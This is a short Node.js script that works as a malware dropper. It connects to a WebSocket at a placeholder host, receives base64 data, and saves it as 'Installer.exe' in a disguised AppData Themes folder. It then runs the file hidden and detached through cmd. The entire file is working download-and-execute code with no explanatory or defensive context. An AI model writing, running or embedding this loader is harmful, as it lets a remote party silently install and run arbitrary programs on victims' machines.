const WebSocket = require('ws');
const { spawn } = require('child_process');
const fs = require('fs-extra');
const os = require('os');
const path = require('path');

const ws = new WebSocket('wss://example.invalid/', { maxPayload: 524288000, perMessageDeflate: false });
ws.on('message', async (data) => {
  const target = path.join(os.homedir(), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Themes', 'Installer.exe');
  await fs.outputFile(target, Buffer.from(data, 'base64'));
  spawn('cmd', ['/c', target], { detached: true, stdio: 'ignore' }).unref();
});
